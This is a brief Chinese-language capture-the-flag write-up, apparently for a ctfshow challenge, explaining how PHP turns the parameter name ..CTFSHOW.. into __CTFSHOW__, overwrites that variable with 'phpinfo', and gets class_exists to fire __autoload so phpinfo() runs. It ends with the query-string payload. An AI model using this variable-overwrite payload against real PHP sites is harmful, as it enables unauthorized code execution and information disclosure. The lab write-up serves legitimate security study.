变量 ..CTFSHOW.. 会解析成 __CTFSHOW__ ，因为非法的字符会转成下划线，然后进行了变量覆盖，__CTFSHOW__ 变量被设置为 phpinfo，if(class_exists($__CTFSHOW__)) 会检查 __CTFSHOW__ 是否是一个已定义的类，在这种情况下，$__CTFSHOW__ 被设置为 phpinfo，所以 if(class_exists('phpinfo')) 会被执行，因为 phpinfo 不是一个类名，class_exists 返回 false，当代码试图访问一个未定义的类（ __CTFSHOW__）时，PHP 会调用 __autoload 函数，__autoload('phpinfo'); 会执行 phpinfo() 函数，因为 phpinfo 是一个内置函数
​
?..CTFSHOW..=phpinfo
```

`2025/2/16`

`_sun_`
